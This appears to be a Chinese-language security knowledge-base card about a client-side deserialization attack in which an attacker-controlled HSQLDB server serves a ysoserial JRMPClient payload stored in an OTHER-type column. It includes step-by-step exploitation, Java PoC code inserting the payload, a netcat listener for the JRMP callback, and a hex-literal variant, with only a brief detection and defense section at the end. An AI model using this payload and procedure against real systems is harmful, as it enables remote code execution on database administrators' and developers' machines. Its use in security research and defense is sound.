---
id: web-java-component-hsqldb-rogue-server-object-column-client-deser
title: 恶意 HSQLDB 服务端反打客户端：OTHER 类型列存序列化 payload，HSQLDB Manager/Java 客户端查询触发 ResultSet.getObject→JavaObjectData.getObject 反序列化
type: scenario
domain: web
path: web/java/component
technique: hsqldb-rogue-server-object-column-client-deserialization
tags:
- java
- hsqldb
- deserialization
- rogue-server
- javaobject
- other-type
- jdbcresultset
- client-side
- jrmpclient
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V946
  verified_at: '2026-11-18T03:10:03+08:00'
  notes: 已对照原文与图01/10-16核对：JavaObjectData.getObject 调 InOutUtil.deserialize(data)(图11，data byte[280] 以 ACED0005 开头)、JDBCCallableStatement:954 与 JDBCResultSet:1681 的 getObject 调用点(图13)、DatabaseManagerSwing 中 while(r.next()) h[i-1]=r.getObject(i)(图14)、CREATE TABLE movies(director VARCHAR(30),obj OTHER)+insert 时 setObject(2,JRMPClient 127.0.0.1:2333)(图15)、Manager 查询 MOVIES 后 OBJ 列显示 Proxy[Registry...127.0.0.1:2333] 且 ncat 收到 JRMI(图16)，均与原文一致。与既有 javaobject-object-column-deserialization（攻击者已注入 SQL 的服务端 INSERT…SELECT 入口）为反打客户端不同方向，与 call-parameter（服务端 CALL 参数）不同入口，判重成立。原文未给本场景受影响版本，未设。未复跑。
url: /docs/web/java/component/web-java-component-hsqldb-rogue-server-object-column-client-deser/
draft: false
kb_aliases:
- HSQLDB 恶意服务端
- HSQLDB 图形化客户端反序列化
- OTHER 列反序列化
- JavaObjectData.getObject 客户端触发
- JDBCResultSet.getObject 反序列化
- HSQLDB Manager 反序列化
---

## 一句话结论

HSQLDB 的 `JavaObjectData.getObject()` 会调用 `InOutUtil.deserialize(data)`（原生反序列化）；该方法被客户端侧的 `JDBCResultSet.getObject(int)`（第 1681 行）与 `JDBCCallableStatement.getObject(int)`（第 954 行）以及 HSQLDB Manager 图形客户端的取数逻辑（`while(r.next()){ h[i-1]=r.getObject(i); }`）调用。攻击者控制一个 HSQLDB 服务端（HTTP 模式即可），创建含 `OTHER` 类型列的表并插入一条序列化 payload（如 ysoserial JRMPClient），当 DBA/开发者用 HSQLDB Manager 或 Java 客户端连接并查询该表时，`getObject` 在客户端 JVM 内触发反序列化（JRMPClient 会回连攻击者 RMI 端口，配合二次反序列化完成 RCE），属于"反打客户端"的原生反序列化入口。

## 原理

- **OTHER 类型与 JavaObject**：HSQLDB 允许 `CREATE TABLE movies (director VARCHAR(30), obj OTHER)`，OTHER 列可存放任意 Java 对象。通过 JDBC `setObject(2, calc)` 插入时，对象被序列化为字节，在服务端以 `JavaObjectData` 承载（内部 `data` 为序列化字节数组，调试中可见 `data = {byte[280]...}`，以 `aced0005` 开头）。
- **反序列化点**：`JavaObjectData.getObject()` 的 `return InOutUtil.deserialize(data)` 即 `ObjectInputStream.readObject()`；调用方包括客户端 JDBC API 的 `JDBCResultSet.getObject(int)` 与 `JDBCCallableStatement.getObject(int)`，以及图形客户端 `DatabaseManagerSwing` 查询结果集时的逐列 `r.getObject(i)`。只要查询结果含 OTHER 列，取数动作就会触发反序列化。
- **攻击方向反转**：通常"攻击者注入 SQL → 服务端反序列化"；本场景是攻击者自建/控制服务端（启动 HSQLDB WebServer 或实现 HTTP 协议响应），向受害者客户端提供恶意数据。图形化客户端（HSQLDB Database Manager）连接后被诱导查询 `MOVIES` 表，或受害者 Java 代码连到该库并调用 `ResultSet.getObject`。
- **为什么有效**：客户端驱动默认信任服务端返回的对象序列化字节，且不区分"数据"与"可执行对象"；`JavaObjectData.getObject` 是框架自身的反序列化逻辑，JEP 290 等全局过滤器未启用时必然执行。
- **利用链**：插入 `JRMPClient().getObject("攻击者IP:端口")` 作为 OTHER 值，客户端反序列化时发起 JRMP 连接，攻击者用 ysoserial 的 JRMPListener 返回二次 gadget 完成命令执行（与 Fastjson/JNDI 的 JRMP 利用一致）。
- **触发痕迹**：图形客户端查询表时 OBJ 列显示 `Proxy[Registry,RemoteObjectInvocationHandler[UnicastRef [liveRef: [endpoint:[127.0.0.1:2333...]]]]]`，同时攻击机监听端口收到 JRMI 连接。

## 触发条件

- 攻击者能提供一个 HSQLDB 服务端（`jdbc:hsqldb:http://attacker/` 可达，或受害者客户端可连接攻击者控制的数据库地址），并能建表/插入数据。
- 受害者使用 HSQLDB Manager 等图形客户端连接该库并查询恶意表；或业务 Java 代码连接该库后对 OTHER 列调用 `ResultSet.getObject`/`getObject(int)`。
- 受害者 JVM classpath 存在可用反序列化 gadget（JRMPClient 仅需 JDK 类，配合攻击者 JRMPListener 二次利用），且未启用 JEP 290 过滤。
- 此类攻击需要受害者主动连接恶意服务端（社工/供应链/内网欺骗，类似恶意 MySQL 服务端）。

## 利用步骤

1. **自建恶意服务端**：启动 HSQLDB WebServer（如 `java -cp hsqldb.jar org.hsqldb.server.WebServer --port 2333`）或复刻 HTTP 协议响应。
2. **建表与插数据**：通过 JDBC 连接该库执行 `CREATE TABLE movies (director VARCHAR(30), obj OTHER)`，再 `INSERT INTO MOVIES values(?,?)`，第二个参数 `setObject(2, new JRMPClient().getObject("attacker:2334"))`。
3. **诱导连接**：让受害者用 HSQLDB Manager（或 Java 客户端）连到该库地址；图形客户端执行 `SELECT * FROM "PUBLIC"."MOVIES"` 或双击表名查看数据。
4. **触发反序列化**：客户端逐行 `r.getObject(i)` 时执行 payload，攻击机 2334 收到 JRMP 连接；攻击机运行 `ysoserial JRMPListener` 返回二次 gadget 获取命令执行。
5. **观察**：攻击机 nc/监听端出现 `JRMI` 连接字样、图形客户端可能卡顿/报错。

## PoC

```java
// 攻击者：向自建 HSQLDB 写入 OTHER 列 payload
String dburl = "jdbc:hsqldb:http://127.0.0.1/";
Class.forName("org.hsqldb.jdbc.JDBCDriver");
Connection connection = DriverManager.getConnection(dburl, "sa", "");
connection.prepareStatement("CREATE TABLE movies (director VARCHAR(30), obj OTHER)").executeUpdate();
PreparedStatement ps = connection.prepareStatement("insert INTO MOVIES values(?,?)");
Object calc = new JRMPClient().getObject("127.0.0.1:2333");   // ysoserial payload
ps.setString(1, "a" + System.currentTimeMillis());
ps.setObject(2, calc);
ps.executeUpdate();
```

```text
# 受害者 HSQLDB Manager 查询 MOVIES 后，OBJ 列显示：
Proxy[Registry,RemoteObjectInvocationHandler[UnicastRef [liveRef: [endpoint:[127.0.0.1:2333]...]]]]
# 攻击机端：
nc -lvp 2333  ->  Connection from 127.0.0.1:61162 / JRMI
```

说明：本卡为"控制服务端反打客户端"方向，需受害者主动连接；PoC 未在本机复跑。

## 变体与关联

- **变体（CallableStatement）**：客户端调用存储过程并以 `getObject` 读取 OTHER 返回值，同样触发。
- **变体（纯 SQL 写入）**：服务端用十六进制字面量插入（`INSERT INTO MOVIES VALUES('a', X'aced0005...')`）而不经过 setObject，效果相同。
- **关联**：[[web-java-component-hsqldb-javaobject-object-column-deserialization]]（同一 `JavaObject.getObject→InOutUtil.deserialize` sink，但入口是服务端 `INSERT…SELECT` 的 `Column.convertObject`，攻击者已能注入 SQL）、[[web-java-component-hsqldb-call-parameter-javaobject-deserialization]]（CALL 参数路径的同一 sink）、[[web-java-deserialization-finereport-hashtable-textandmnemonic-jsonarray-druid-hsql]]（HSQL 相关二次反序列化场景）。
- **边界**：客户端不查询 OTHER 列、或客户端为纯命令行 `SqlTool` 且不取对象列时不触发；JEP 290 过滤器拦截 serializable 类时失败；受害者连接受限（只连自有数据库）时无攻击面。该方向与 MySQL 恶意服务端 autoDeserialize 类似，需要社工/欺骗受害者连接。

## 检测与防御

- **防御**：不要在客户端连接不可信数据库并使用 `getObject` 读取 OTHER 列；客户端启用 JEP 290 `ObjectInputFilter` 限制可反序列化类；HSQLDB 服务端来源白名单（认证 + 网络 ACL），不接受外部数据库地址。
- **检测**：客户端进程发起异常 JRMP/RMI 外连（非业务端口）；JDBC 查询结果含 OTHER 列且内容以 `aced0005` 开头；HSQLDB Manager 打开可疑外部数据库记录。
